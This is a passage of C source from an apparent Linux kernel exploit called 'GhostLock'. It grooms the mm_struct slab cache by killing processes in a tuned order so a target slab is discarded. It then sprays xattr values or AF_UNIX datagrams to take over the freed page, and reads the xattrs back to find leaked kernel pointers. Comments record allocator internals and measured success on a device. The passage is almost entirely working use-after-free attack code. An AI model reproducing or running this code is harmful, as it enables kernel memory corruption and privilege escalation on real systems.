                        r6_post_s.mm.num_objs == r6_mm_pre_objs - 36 &&
                        r6_post_s.mm.active_objs < r6_mm_pre_active);
        long skb_ds = r6_post_s.skbuff.num_slabs - r6_skb_pre_ns;
        long skb_dn = r6_post_s.skbuff.num_objs - r6_skb_pre_no;
        long dma_ds = r6_post_s.dma4k.num_slabs - r6_dma_pre_ns;
        long dma_dn = r6_post_s.dma4k.num_objs - r6_dma_pre_no;
        int pcp_ok = (r6_pcp1 == r6_pcp0 + 1);
        int hh_ok = (r6_post_z.hh == g_r6_hh0 &&
                     r6_post_z.hh == r6_pre_z.hh);
        long r6_post_f4k = 0;
        int f4k_post_ok = (r6_f4k_calc(&r6_post_s.dma4k,
                                       &r6_post_f4k) == 0 &&
                           r6_post_f4k > 0);
#ifdef GL_R7_TPL_CAPTURE
        long r7_post_floor = r6_zone_a_floor(&r6_post_z);
        int r7_zone_ok = (r6_post_z.hh == 0 &&
                          r6_zone_A(&r6_post_z) >= r7_post_floor + 256);
        int verify_ok = mm_guard && skb_ds == 0 && skb_dn == 0 &&
                        dma_ds == g_r7_tpl_groups + 1 &&
                        dma_dn == 8 * g_r7_tpl_groups + 1 &&
                        r7_f4k_delta == 1 &&
                        r6_post_f4k == r7_base_f4k + 1 &&
                        hh_ok && r7_zone_ok;
#else
        int verify_ok = mm_guard && skb_ds == 0 && skb_dn == 0 &&
                        dma_ds == 0 && dma_dn == 0 && pcp_ok && hh_ok &&
                        f4k_post_ok;
#endif

        printf("[reclaim] r6-prep: free=%ld cma=%ld hh=%ld A=%ld min=%ld "
               "low=%ld high=%ld managed=%ld hh0=%ld max_hh_eff=%ld "
               "A_FLOOR=%ld C_des=%ld scratch=%ld A0=%ld A0_req=%ld\n",
               r6_zpw.free_p, r6_zpw.cma, r6_zpw.hh, r6_A0, r6_zpw.min,
               r6_zpw.low, r6_zpw.high, r6_zpw.managed, g_r6_hh0,
               r6_max_hh_eff, r6_A_floor, r6_C_des,
               2 * r6_C_des, r6_A0, r6_A0_req);
        printf("[reclaim] r6-prewarm: target=%ld N=%ld keep=%ld freed=%ld "
               "skbuff_free=%ld\n",
               r6_target_skb, r6_N, r6_keep_count, r6_discard_count,
               r6_cache_free(&r6_spw.skbuff));
        printf("[reclaim] r6-drain: sent=%ld A=%ld F4k=%ld skbuff_free=%ld "
               "phase=1\n",
               r6_sent_phase1, r6_A_phase1, r6_F4k_phase1,
               r6_skbfree_phase1);
        printf("[reclaim] r6-drain: confirmed_empty=1 fallback_slabs=%ld "
               "conf_pages=%ld A_conf0=%ld A_final_min=%ld seeded=0 "
               "phase=2a\n",
               r6_f4k_2a, r6_cres_2a.conf_pages, r6_cres_2a.A_conf0,
               r6_cres_2a.A_min);
        printf("[reclaim] r6-drain: confirmed_empty=1 fallback_slabs=%ld "
               "conf_pages=%ld A_conf0=%ld A_final_min=%ld seeded=8 "
               "phase=final\n",
               r6_f4k_final, r6_cres_final.conf_pages,
               r6_cres_final.A_conf0, r6_cres_final.A_min);
        printf("[reclaim] r6-params: F_init=%ld F_after=%ld A_post=%ld "
               "pad=%ld dummy=%ld seed=%ld reset_kills=%ld reset_drop=%ld "
               "D=%ld per_sock_cap=%ld maxmsgs=%ld drain_msgs=%ld "
               "seed_dma_free=%ld seed_f4k=%ld\n",
               r6_F_init, r6_F_after, r6_A_post, r6_pad, r6_dummy_sent,
               r6_seed_sent, r6_reset_kills, r6_reset_drop, r6_D,
               r6_per_cap, r6_maxmsgs, r6_drain_msgs, r6_seed_dma_free,
               r6_seed_f4k);
#ifdef GL_R7_TPL_CAPTURE
        printf("[reclaim] r6-post: mm=%ld/%ld/%ld->%ld/%ld/%ld "
               "skbuff_delta=(%ld,%ld) dma4k_delta=(%ld,%ld) "
               "f4k_delta=%ld tpl_groups=%ld tpl_msgs=%ld "
               "pcp0=%ld->pcp1=%ld hh=%ld->%ld A=%ld "
               "free=%ld->%ld guard=%s\n",
               r6_mm_pre_slabs, r6_mm_pre_objs, r6_mm_pre_active,
               r6_post_s.mm.num_slabs, r6_post_s.mm.num_objs,
               r6_post_s.mm.active_objs, skb_ds, skb_dn, dma_ds, dma_dn,
               r7_f4k_delta, g_r7_tpl_groups, g_r7_tpl_msgs,
               r6_pcp0, r6_pcp1, r6_pre_z.hh, r6_post_z.hh,
               r6_zone_A(&r6_post_z), r6_free_pre, r6_free_post,
               verify_ok ? "ok" : "fail");
#else
        printf("[reclaim] r6-post: mm=%ld/%ld/%ld->%ld/%ld/%ld "
               "skbuff_delta=(%ld,%ld) dma4k_delta=(%ld,%ld) "
               "pcp0=%ld->pcp1=%ld (want +1) hh=%ld->%ld "
               "free=%ld->%ld guard=%s\n",
               r6_mm_pre_slabs, r6_mm_pre_objs, r6_mm_pre_active,
               r6_post_s.mm.num_slabs, r6_post_s.mm.num_objs,
               r6_post_s.mm.active_objs, skb_ds, skb_dn, dma_ds, dma_dn,
               r6_pcp0, r6_pcp1, r6_pre_z.hh, r6_post_z.hh, r6_free_pre,
               r6_free_post, verify_ok ? "ok" : "fail");
#endif
        fflush(stdout);
        if (!verify_ok) {
#ifdef GL_R7_TPL_CAPTURE
            r6_abortf(6, "ABORT-CAPTURE-VERIFY",
                      "R7 mm_guard=%d skbuff_delta=(%ld,%ld) "
                      "dma4k_delta=(%ld,%ld) want=(%ld,%ld) "
                      "f4k_delta=%ld post_f4k=%ld base_f4k=%ld "
                      "tpl_groups=%ld tpl_msgs=%ld hh=%ld/%ld/%ld "
                      "A=%ld floor=%ld",
                      mm_guard, skb_ds, skb_dn, dma_ds, dma_dn,
                      g_r7_tpl_groups + 1, 8 * g_r7_tpl_groups + 1,
                      r7_f4k_delta, r6_post_f4k, r7_base_f4k,
                      g_r7_tpl_groups, g_r7_tpl_msgs,
                      r6_pre_z.hh, r6_post_z.hh, g_r6_hh0,
                      r6_zone_A(&r6_post_z), r7_post_floor);
#else
            r6_abortf(6, "ABORT-CAPTURE-VERIFY",
                      "mm_guard=%d skbuff_delta=(%ld,%ld) "
                      "dma4k_delta=(%ld,%ld) pcp=%ld->%ld want=%ld "
                      "hh=%ld/%ld/%ld f4k_post=%ld",
                      mm_guard, skb_ds, skb_dn, dma_ds, dma_dn, r6_pcp0,
                      r6_pcp1, r6_pcp0 + 1, r6_pre_z.hh,
                      r6_post_z.hh, g_r6_hh0, r6_post_f4k);
#endif
        }
        g_reclaim_ok = 1;
        mm_before_free = r6_mm_pre_slabs;
        mm_mid_free = r6_post_s.mm.num_slabs;
        mm_after_free = r6_post_s.mm.num_slabs;
        dma_before = r6_dma_pre_ns;
        dma_prefilled = r6_seed_post.dma4k.num_slabs;
        dma_after_burst = r6_post_s.dma4k.num_slabs;
        burst_sends = 0;
    }
    printf("[gl] spray done, entering GhostLock stage\n");
    fflush(stdout);
#else
#ifdef GL_NO_SHRINK
    /* Now the target slab is frozen.  Free one object from each of the aligned
     * wave slabs: the 15th insertion drains the per-CPU chain, which moves the
     * target (still non-empty) onto the node partial list.  Only after that may
     * the target be emptied -- the blanket release does that, and it does it
     * first on purpose.
     *
     * Under GL_FIXED_GEOM there is no `dw` wave (its base comes from the slab
     * counters we do not have), so this block must run anyway -- otherwise the
     * whole empty+spray window is skipped and the device never even attempts
     * the reclaim (measured: dev-groom-r5..r8 printed "spray armed=1" and then
     * nothing, because this guard was false). */
#if defined(GL_FIXED_GEOM)
    if (1) {
#else
    if (dw && dw_base >= 0) {
#endif
        long b3_pre_release = -1;
        long mm_slabs_pre_spray = -1;
        long mm_total_pre_spray = -1;
#ifdef GL_FIXED_GEOM
        int fixed_hit = 0;
        int fixed_drain_pushes = 0;
        /* groom-v4 fixed-geometry release sequence (r3 order):
         *   1. open /proc/A/mem (fail-closed).  It holds a reference to A's
         *      mm, so A's mm_struct object survives A's exit and the target
         *      slab stays FULL (inuse=36) while the expensive churn runs.
         *   2. kill A + waitpid (thread group empty, mm_users=0) while
         *      pre/post stay alive, then 2x drop_active_mm() to clear every
         *      CPU's active_mm borrow of A's mm (the ksnitch threads ran on
         *      all CPUs).  The target slab is still full, so nothing is frozen
         *      or exposed to other CPUs during this churn.
         *   3. release pre[0..34] + post[0..34].  These are pinned CPU2
         *      single-threaded sleepers (their mm can only be borrowed on
         *      CPU2, and the parent runs on CPU2 after each waitpid), so the
         *      first free of a target-slab member freezes the target slab on
         *      CPU2's partial chain; afterwards the target slab holds only A's
         *      object (inuse=1).  post[35] and B stay alive.
         *   4. 16 ballast pushes (distinct full slabs, pinned CPU2) unfreeze
         *      the target slab (inuse=1, nonempty) onto the node partial list.
         *   5. (device) sample the cache via the cached /proc/slabinfo fd
         *      right before the release syscall (Fix C).
         *   6. close the memfd on CPU2 => final mmdrop => free_mm =>
         *      kmem_cache_free on CPU2 => A's object freed => target
         *      inuse 1->0 while on node partial and nr_partial >= min_partial
         *      => discard_slab().  No printf/sysfs read/allocation after this
         *      close until sendmmsg.
         * Steps 3-6 run back-to-back (~0.1-0.2s on the device), so the target
         * slab is partial/exposed for only a fraction of a second. */
        report_mm_cache("DIAG before fixed release window");
        mm_slabs_pre_spray = g_last_mm_slabs;
        mm_total_pre_spray = g_last_mm_total;
        b3_pre_release = buddy_order3();
        {
            int leak_mem_fd = -1;
            int hit = 0;
            int drain_pushes = 0;
            long a_pos_fixed = (long)pre_count;
            long win_first = a_pos_fixed - ((long)objects_per_slab - 1);
            long win_last = a_pos_fixed + ((long)objects_per_slab - 1);

            if (pre_count != objects_per_slab - 1 || g_pad_n != 0) {
                fprintf(stderr, "[groom] FATAL: fixed geometry invariant "
                        "broken: pre_count=%zu want=%zu pad_n=%zu\n",
                        pre_count, objects_per_slab - 1, g_pad_n);
                fflush(stderr);
                for (;;)
                    pause();
            }

            if (leak.pid > 0)
                leak_mem_fd = open_mem(leak.pid);
            if (leak_mem_fd < 0) {
                fprintf(stderr, "[reclaim] FATAL: open /proc/%d/mem failed: "
                        "%s; fixed-geom A-last requires the memfd -> "
                        "fail-closed\n", leak.pid, strerror(errno));
                fflush(stderr);
                for (;;)
                    pause();
            }
            printf("[reclaim] A memfd=%d open for pid=%d; target inuse=1 "
                   "held until close\n", leak_mem_fd, leak.pid);
            fflush(stdout);

            /* Kill A first while pre/post are still alive: the open memfd
             * keeps A's mm_struct object allocated, so the target slab stays
             * full during the active_mm churn. */
            if (leak.pid > 0) {
                kill(leak.pid, SIGKILL);
                waitpid(leak.pid, NULL, 0);
                leak.pid = -1;
            }
            usleep(50000);
            drop_active_mm();
            usleep(100000);
            drop_active_mm();

            /* Release the target slab's other occupants (pre[0..34] and
             * post[0..34]).  No churn after this: these children were pinned
             * to CPU2 from fork, and the parent's waitpid wakeups on CPU2 drop
             * any active_mm borrow in finish_task_switch. */
            for (long k = win_first; k <= win_last; k++) {
                if (k == a_pos_fixed)
                    continue;       /* A was killed above */
                struct proc_ref *r = NULL;
                if (k >= 0 && k < a_pos_fixed)
                    r = &pre[k];
                else if (k > a_pos_fixed) {
                    long pidx = k - a_pos_fixed - 1;
                    if (pidx >= 0 &&
                        pidx < (long)objects_per_slab - 1)
                        r = &post[pidx];
                }
                if (r && r->pid > 0) {
                    kill(r->pid, SIGKILL);
                    waitpid(r->pid, NULL, 0);
                    r->pid = -1;
                    if (r->mem_fd >= 0) {
                        close(r->mem_fd);
                        r->mem_fd = -1;
                    }
                    hit++;
                }
            }

            for (int k = 0; k < GL_FIXED_DRAIN_PUSHES; k++) {
                size_t idx = 1 +
                    (size_t)(GL_FIXED_PREFILL + k) * objects_per_slab;
                if (!g_ballast || idx >= g_ballast_n ||
                    g_ballast[idx].pid <= 0)
                    continue;
                kill(g_ballast[idx].pid, SIGKILL);
                waitpid(g_ballast[idx].pid, NULL, 0);
                g_ballast[idx].pid = -1;
                drain_pushes++;
            }
            if (drain_pushes != GL_FIXED_DRAIN_PUSHES) {
                fprintf(stderr, "[reclaim] FATAL: fixed drain pushes %d != %d; "
                        "target may still be frozen; fail-closed before "
                        "closing A memfd\n",
                        drain_pushes, GL_FIXED_DRAIN_PUSHES);
                fflush(stderr);
                for (;;)
                    pause();
            }

            fixed_hit = hit;
            fixed_drain_pushes = drain_pushes;
#ifdef GL_DEVICE_BUILD
            /* Fix C: re-sample the cache immediately before the release that
             * is supposed to discard the target slab.  The sample at "DIAG
             * before fixed release window" was taken before the multi-second
             * active_mm churn; background discards/allocations in that window
             * could make post < pre with the target slab still alive (walk on
             * a stale page -> panic) or mask a real discard.  This uses the
             * cached /proc/slabinfo fd (no open, no printf, no malloc; the
             * seq_file buffer was allocated at the first report) and runs
             * while the target slab still holds A's object, so no order-3
             * block is free yet. */
            {
                struct mm_slabinfo pre_mi;
                if (mm_slabinfo_read(&pre_mi) == 0) {
                    mm_slabs_pre_spray = pre_mi.num_slabs;
                    mm_total_pre_spray = pre_mi.num_objs;
                    g_mm_objects_pre_spray = pre_mi.active_objs;
                    g_last_mm_slabs = pre_mi.num_slabs;
                    g_last_mm_total = pre_mi.num_objs;
                    g_last_mm_objects = pre_mi.active_objs;
                } else {
                    mm_slabs_pre_spray = -1;
                    mm_total_pre_spray = -1;
                    g_mm_objects_pre_spray = -1;
                    g_last_mm_slabs = -1;
                    g_last_mm_total = -1;
                    g_last_mm_objects = -1;
                }
            }
#endif
            close(leak_mem_fd);
            leak_mem_fd = -1;
            /* No syscall, printf, sysfs read or allocation from here to the
             * first sendmmsg below. */
        }
#else
        /* The drain above already moved the target slab (still non-empty) onto the node
         * partial list.  Emptying it NOW -- with nothing else released in
         * between -- is what makes its last free take the
         * "!new.inuse && n->nr_partial >= min_partial" path and discard it.
         * Deferring this to the blanket release later lets the chain state
         * change underneath us and the discard never happens. */
        /* Order matters: the discard happens inside the free that takes the
         * target slab to inuse == 0, and anything still allocating after that
         * point can take the freed order-3 block before the spray does.  So the
         * objects that are most likely to BE in the target slab are freed last,
         * immediately before the spray:
         *
         *   1. post  -- forked right after the leaker, so normally the NEXT
         *      slab (it fills the target slab's free slots only when the
         *      leaked object is not in the last slot, which is why low-slot
         *      runs used to never discard -- notes/EVIDENCE.md §九·四补);
         *   2. boundary -- the first object of the run, so it may be in the
         *      target slab or in the page before it;
         *   3. pre -- its TAIL is adjacent to the leaker, so the last frees of
         *      this loop are the target slab's own objects.  They end right
         *      before the spray. */
#ifdef GL_GROOM_ONLY
        {
            long z0 = zone_free_pages();
            g_zone0 = z0;
            printf("[groom-only] zone free pages at window start: %ld\n", z0);
            fflush(stdout);
        }
#endif
        /* G3 (review2): buddyinfo must be sampled BEFORE the release window.
         * Reading /proc/buddyinfo opens a file, and the project's own notes warn
         * that such an allocation can steal the just-discarded order-3 block.
         * The old code called buddy_order3() after the release, immediately
         * before the spray -- exactly the forbidden window. */
        b3_pre_release = buddy_order3();

        /* Empty the TARGET page first, and nothing else.
         *
         * Every child that exits frees its mm and can allocate (page tables,
         * vm_area_structs), and any allocation of this cache pops the chain
         * head -- which is where the target page sits right after the drain.
         * Freeing the target page's own objects first, before the others, is
         * what keeps it on the node list until its last object goes. */
        {
            int hit = 0;
            /* Work out the slab's occupants from the ORDER of our own forks
             * instead of assuming they are all in pre[]/post[]: with the leaked
             * slot at 35 the page reaches back into the padding children, and
             * an index computed as pre_count - slot wraps around (measured on
             * gl-unixprobeq-r22: slot=35, only 31 of 36 objects released here).
             *
             * The sequence is: pad[0..pad_n-1], pre[0..pre_count-1], leaker A,
             * post[0..objects_per_slab-1].  A's position in it is
             * pad_n + (pre_count - 1) ... plus one, and the page spans
             * [A - slot, A + (objects_per_slab-1-slot)]. */
            long a_pos = (long)g_pad_n + (long)pre_count;   /* index of A */
            long first = a_pos - (long)g_gl_slot;
            long last = a_pos + ((long)objects_per_slab - 1 - (long)g_gl_slot);
            for (long k = first; k <= last; k++) {
                if (k == a_pos)
                    continue;               /* A is killed last, below */
                struct proc_ref *r = NULL;
                if (k >= 0 && k < (long)g_pad_n)
                    r = &g_pad[k];
                else if (k >= (long)g_pad_n &&
                         k < (long)g_pad_n + (long)pre_count)
                    r = &pre[k - (long)g_pad_n];
                else if (k > a_pos && k - a_pos - 1 < (long)objects_per_slab)
                    r = &post[k - a_pos - 1];
                if (r && r->pid > 0) {
                    kill(r->pid, SIGKILL);
                    waitpid(r->pid, NULL, 0);
                    r->pid = -1;
                    hit++;
                }
            }
            /* The leaker's own mm is the 36th object of that page: freeing it
             * LAST, still inside this tight block, is what makes the page
             * empty while it is on the node partial list.  Leaving it for the
             * later blanket release loses the page -- measured on
             * gl-unixprobeq-r20/r21, where only 33 of 36 objects went away
             * here and no discard followed. */
            if (leak.pid > 0) {
                kill(leak.pid, SIGKILL);
                waitpid(leak.pid, NULL, 0);
                leak.pid = -1;
                hit++;
            }
            /* G5 (review2): `first` can be -1 (slot == objects_per_slab-1 with
             * pad_n == 0), in which case one occupant is never released and the
             * page is not emptied -- the discard silently does not happen.  The
             * old code dropped `hit` into (void); record it as a hard warning so
             * a missing discard is visible in the log before the guard fires. */
            printf("[groom] target-slab release: hit=%d want=%d "
                   "(slot=%d pad_n=%zu first=%ld last=%ld)%s\n",
                   hit, (int)objects_per_slab - 1, (int)g_gl_slot, g_pad_n,
                   first, last,
                   hit == (int)objects_per_slab - 1
                       ? "" : "  WARN: page NOT fully emptied");
            fflush(stdout);
        }
        kill_processes(post, objects_per_slab);
        close_process_fds(post, objects_per_slab);
        if (boundary.pid > 0) {
            kill(boundary.pid, SIGKILL);
            waitpid(boundary.pid, NULL, 0);
            boundary.pid = -1;
        }
        if (boundary.mem_fd >= 0) {
            close(boundary.mem_fd);
            boundary.mem_fd = -1;
        }
        kill_processes(pre, pre_count);
        close_process_fds(pre, pre_count);
        mm_slabs_pre_spray = g_last_mm_slabs;
        mm_total_pre_spray = g_last_mm_total;
#endif /* GL_FIXED_GEOM */
        /* Spray HERE, before any diagnostic.
         *
         * report_mm_cache()/slab_sysfs() read slab counters; on QEMU that opens
         * sysfs files, and on the device it reads the cached /proc/slabinfo fd
         * (opened at the first report, well before this window).  A first open
         * allocates a struct file/dentry -- exactly enough to take the order-3
         * block we just freed.  The reference implementation documents the same
         * trap ("no track_mm_page('drained') here: the tracefs open does a
         * zeroed order-3 kmalloc that steals the just-discarded page").  So the
         * xattr spray runs first and the counters are sampled afterwards. */
        if (g_s2_mode) {
            /* Freeing the leaker/pre/post objects above has just returned the
             * target order-3 page to the buddy allocator; taking it now with
             * the pipe resize is the whole point of the prototype. */
            s2_reclaim_and_park(target_page);
        }
        g_mm_slabs_pre_spray = mm_slabs_pre_spray;
        g_mm_total_pre_spray = mm_total_pre_spray;
        g_mm_objects_pre_spray = g_last_mm_objects;
        if (g_xattr_armed) {
#ifdef GL_FORCE_UNIX_SPRAY
            int calls = 0;   /* device rehearsal: only the AF_UNIX path is usable */
#else
            int calls = xattr_spray(g_xattr_payload, XATTR_MAX_CALLS);
#endif
            g_xattr_armed = 0;
            if (calls <= 0) {
                /* The device denies setxattr to the shell domain, so the 32 KiB
                 * order-3 allocation has to come from a datagram whose skb data
                 * area is order-3 (SPRAY_BYTES=32448, GL_SPRAY_ORDER3).
                 *
                 * Sent with sendmmsg() in batches: one send() per datagram
                 * makes the burst slow enough that other allocations can take
                 * the block that was just freed (measured: 448 datagrams issued
                 * one at a time missed on gl-unixprobeq-r11..r17, while the
                 * 256 setxattr() calls of the very same groom hit). */
                int sent = 0;
                struct mmsghdr mmsg[16];
                struct iovec iov[16];
                for (int i = 0; i < 16; i++) {
                    iov[i].iov_base = g_xattr_payload;
                    iov[i].iov_len = SPRAY_BYTES;
                    memset(&mmsg[i], 0, sizeof mmsg[i]);
                    mmsg[i].msg_hdr.msg_iov = &iov[i];
                    mmsg[i].msg_hdr.msg_iovlen = 1;
                }
                int sock = 0, idle = 0;
                while (sent < SPRAY_BURST_MAX && idle < (int)SPRAY_SOCKS) {
                    int *pair = spray_sockets[1][sock];
                    int want = SPRAY_BURST_MAX - sent;
                    if (want > 16)
                        want = 16;
                    int got = sendmmsg(pair[0], mmsg, want, MSG_DONTWAIT);
                    if (got <= 0) {
                        /* This socket's queue is full; move on instead of
                         * giving up -- one socket only holds ~14 of these. */
                        sock = (sock + 1) % SPRAY_SOCKS;
                        idle++;
                        continue;
                    }
                    sent += got;
                    idle = 0;
                    sock = (sock + 1) % SPRAY_SOCKS;
                }
                printf("[reclaim] tight spray: af_unix=%d (order-3 datagrams, "
                       "order3 free after %ld)\n", sent, buddy_order3());
                fflush(stdout);
            }
            printf("[reclaim] tight spray: xattr=%d (order3 free before %ld)\n",
                   calls, b3_pre_release);
            fflush(stdout);
#ifdef GL_FIXED_GEOM
            printf("[groom] fixed window: released=%d (pre0..34+post0..34; "
                   "A skipped), drain pushes=%d, A memfd closed before spray; "
                   "post35/B alive\n", fixed_hit, fixed_drain_pushes);
            fflush(stdout);
#endif
#ifdef GL_XATTR_READBACK
            /* Which of the 256 xattrs is the one backed by the discarded slab?
             *
             * Without readable slab counters (the xattr path), the payload
             * itself is the witness: read every value back and
             * look for the page the kernel touched (the walk writes the owner
             * task into the fake lock's ->owner, and our marker is at payload
             * offset 0 = S+0x20, so the lock's owner is at 0x40+0x18=0x58).
             * Finding a canonical kernel pointer there proves both the reclaim
             * and that this xattr is the page we control. */
            {
                static unsigned char rb[XATTR_PAYLOAD];
                int hits = 0;
                for (int i = 0; i < calls && i < XATTR_MAX_CALLS; i++) {
                    char nm[32];
                    snprintf(nm, sizeof nm, "security.k%d", i);
#ifdef GL_MEMFD_XATTR
                    snprintf(nm, sizeof nm, "user.k%d", i);
                    ssize_t rn = fgetxattr(g_memfd, nm, rb, sizeof rb);
#else
                    ssize_t rn = getxattr(g_xattr_path[i], nm, rb, sizeof rb);
#endif
                    if (rn < 0x60)
                        continue;
                    uint64_t owner;
                    memcpy(&owner, rb + 0x58, 8);
                    if (owner >= 0xffff000000000000ull) {
                        printf("[reclaim] xattr readback: idx=%d owner=%#llx "
                               "marker=%#llx\n", i,
                               (unsigned long long)owner,
                               (unsigned long long)*(uint64_t *)rb);
                        hits++;
                    }
                }
                printf("[reclaim] xattr readback: %d page(s) carrying a kernel "
                       "pointer in fake lock->owner\n", hits);
                fflush(stdout);
            }
#endif
        }
        /* Discard guard: the spray above is the allocation that must have taken
         * the discarded order-3 block.  On the 5/7 successful grooms the
         * mm_struct cache loses exactly one slab in this window (46 -> 45 in
         * gl-unixprobeq-r24..r32 / scapq-r3); on the 2/7 failures it does not,
         * and walking a stale fake lock panics.  QEMU: counters unreadable
         * keeps the old fail-open.  Device: counters come from /proc/slabinfo
         * and the guard is fail-closed. */
        {
#ifdef GL_DEVICE_BUILD
            struct mm_slabinfo post_mi;
            int post_ok = (mm_slabinfo_read(&post_mi) == 0);
            long post = post_ok ? post_mi.num_slabs : -1;
            long post_total = post_ok ? post_mi.num_objs : -1;
            if (mm_slabs_pre_spray > 0 && post > 0 &&
                mm_total_pre_spray > 0 && post_ok) {
                /* Fail-closed: require BOTH a slab-count drop AND the object
                 * count to fall by at least one full order-3 slab (36).  The
                 * device cache has order-0 fallback slabs (4 objects), and an
                 * order-0 target would make target_page/slot wrong; such a
                 * discard drops only 4 objects and must NOT open the walk. */
                g_reclaim_ok =
                    (post < mm_slabs_pre_spray &&
                     mm_total_pre_spray - post_total >=
                         (long)objects_per_slab);
            } else {
                g_reclaim_ok = 0;
                printf("[groom] discard guard UNAVAILABLE: slab counters are "
                       "unreadable (%ld -> %ld) -- device guard is "
                       "FAIL-CLOSED\n", mm_slabs_pre_spray, post);
            }
            printf("[groom] discard guard: mm slabs %ld -> %ld ok=%d%s\n",
                   mm_slabs_pre_spray, post, g_reclaim_ok,
                   g_reclaim_ok ? "" : "  (will abort before the walk)");
            printf("[groom] discard guard: total_objects %ld -> %ld "
                   "objects %ld -> %ld\n",
                   mm_total_pre_spray, post_total,
                   g_mm_objects_pre_spray,
                   post_ok ? post_mi.active_objs : -1);
#else
            long post = slab_sysfs("slabs");
            /* The discard has to have happened by the time our spray runs, else
             * the datagram/xattr that would carry the page came too early and
             * the walk would read whatever later took the block.  A drop that
             * only shows up in the later drain phases is exactly that failure
             * (unixcapture-r3: 61 -> 61 at spray time, 50 later, then
             * NULL deref at 0x38 inside rt_mutex_adjust_prio_chain). */
            if (mm_slabs_pre_spray > 0 && post > 0)
                g_reclaim_ok = post < mm_slabs_pre_spray;
            else
                printf("[groom] discard guard UNAVAILABLE: slab counters are "
                       "unreadable (%ld -> %ld) -- guard is FAIL-OPEN here; on "
                       "the device a missed discard therefore panics the walk\n",
                       mm_slabs_pre_spray, post);
            printf("[groom] discard guard: mm slabs %ld -> %ld ok=%d%s\n",
                   mm_slabs_pre_spray, post, g_reclaim_ok,
                   g_reclaim_ok ? "" : "  (will abort before the walk)");
#endif
            fflush(stdout);
        }
        report_mm_cache("DIAG after target emptied (tight)");
        /* groom-v4: the fixed-geometry target discard is driven by the A-last
         * memfd close inside the release window, before the spray.  The old
         * post-spray fixed final drain was out of range (s=26..38 past
         * ballast_n) and is intentionally removed. */
#ifdef GL_GROOM_ONLY
        printf("[groom-only] zone free pages after the spray: %ld (delta %+ld; "
               "a discarded 32 KiB slab is +8)\n", zone_free_pages(),
               zone_free_pages() - g_zone0);
        fflush(stdout);
#endif
    }
#ifdef GL_GROOM_ONLY
    printf("[groom-only] done (zone samples were taken around the discard "
           "window)\n");
    fflush(stdout);
    _exit(0);
#endif
    __atomic_store_n(&g_occ_stop, 1, __ATOMIC_RELEASE);
    for (int i = 0; i < occ_made; i++)
        pthread_join(occ_tids[i], NULL);
#ifndef GL_DEVICE_BUILD
    report_mm_cache("DIAG after seed drain");
#endif
#endif

    /* --- 2. Drain the per-CPU partial chain -------------------------------
     * Free one object from each of `SEED_SLABS` DIFFERENT seed slabs.  Each
     * free goes through put_cpu_partial(), and once the frozen chain exceeds
     * cpu_partial (13 for mm_struct) __unfreeze_partials() runs and moves
     * every frozen partial -- including the target slab that step 1 emptied --
     * to the node partial list, where discard_slab() can see it.
     *
     * Freeing several objects from the SAME slab would not do this: the chain
     * counts slabs, not objects, so the pobjects accounting would only ever
     * see one entry. */
    for (size_t seed = 0; seed < SEED_SLABS; seed++) {
        struct proc_ref *second = &seeds[seed * objects_per_slab + 1];
        if (second->mem_fd >= 0) {
            close(second->mem_fd);
            second->mem_fd = -1;
        }
        /* Freeing an *object* is what pushes a slab onto the per-CPU partial
         * chain and can therefore trigger unfreeze_partials().  Closing the
         * parent's /proc/<pid>/mem fd does NOT free one: proc_mem_open() takes
         * its mmgrab once per open and mem_release() drops it only when the
         * LAST file reference goes, and the child itself is still alive and
         * still holds its own mm.  Measured consequence (work/diag/mmref-r4.txt
         * and the "DIAG after drain" line): cpu_slabs stayed at 6 across this
         * step, i.e. nothing was inserted, no drain ran, and the target slab --
         * already frozen because the leaker died in step 1 -- was never flushed
         * to the node partial list, so discard_slab() never saw it.
         *
         * Killing the object instead gives one genuine full -> partial
         * transition per seed slab, which is what the chain accounting counts. */
        if (second->pid > 0) {
            kill(second->pid, SIGKILL);
            waitpid(second->pid, NULL, 0);
            second->pid = -1;
        }
    }

#ifndef GL_DEVICE_BUILD
    report_mm_cache("DIAG after drain");
#endif

    /* Blanket release: nothing of ours may still hold an mm_struct.
     *
     * GDB showed the target slab still owning a live mm_struct with comm
     * "exploit" after shrink (r50-take-r27.log: mm->owner -> pid 0x0ba3), so
     * some collection was still alive.  Rather than reason about which one --
     * held / pre / post / seeds / boundary / leak have different lifetimes and
     * that reasoning has already been wrong twice -- kill and close every
     * collection we own.  shrink() discards ANY fully-empty slab and does not
     * consult min_partial, so the partial-list saturation the seeds provided is
     * no longer needed by the time we get here. */
    /* ORDER MATTERS, and it is the opposite of the intuitive one.
     *
     * The leaker (object 35 of the target slab) was already killed in step 1,
     * so the target slab is one object short of full.  Its very next free --
     * whichever of boundary/pre goes first here -- takes it from "full" to
     * "partial", and __slab_free() FREEZES it onto the per-CPU chain at that
     * moment:
     *
     *     if ((!new.inuse || !prior) && !was_frozen) { ... new.frozen = 1; }
     *
     * Every later free of that slab then hits `if (was_frozen) return;` and the
     * discard condition is never even evaluated.  So the slab can only be
     * dropped by a later unfreeze_partials() drain, and that drain has to
     * happen *after* the slab is empty.
     *
     * Freeing the bulk first (held, seeds) and the target last means the last
     * drain happens before the target is empty, and it survives -- measured:
     * mm_users = mm_count = 0 (so the last object really was released) yet
     * 38 slabs -> 14 and page S was still not ours.
     *
     * Hence: empty the target slab FIRST, so that the many insertions that the
     * bulk of the frees push onto the per-CPU chain perform the drain while the
     * target sits there empty and ready to be discarded. */
    kill_processes(pre, pre_count);
    close_process_fds(pre, pre_count);
    if (boundary.pid > 0) {
        kill(boundary.pid, SIGKILL);
        waitpid(boundary.pid, NULL, 0);
        boundary.pid = -1;
    }
    if (boundary.mem_fd >= 0) {
        close(boundary.mem_fd);
        boundary.mem_fd = -1;
    }
#ifndef GL_DEVICE_BUILD
    report_mm_cache("DIAG target slab emptied first");
#endif

    kill_processes(held, held_count);
    close_process_fds(held, held_count);
    kill_processes(post, objects_per_slab);
    close_process_fds(post, objects_per_slab);
    kill_processes(seeds, SEED_SLABS * objects_per_slab);
    close_process_fds(seeds, SEED_SLABS * objects_per_slab);
#ifndef GL_DEVICE_BUILD
    report_mm_cache("DIAG after blanket release");
#endif

#ifdef GL_HOLD_AFTER_RELEASE
    /* Observation window: everything that could hold an mm reference has been
     * released, and the spray has not run yet, so the leaked mm_struct is
     * either fully freed (mm_users == mm_count == 0) or pinned by exactly the
     * reference we need to find. */
    printf("[gdb] HOLD after release mm=%#llx page=%#llx\n",
           (unsigned long long)shared->mm,
           (unsigned long long)target_page);
    fflush(stdout);
    sleep(GL_HOLD_AFTER_RELEASE);
#endif

#if defined(GL_NO_SHRINK) && GL_DRAIN_WAVES > 0
    /* Optional, OFF by default.
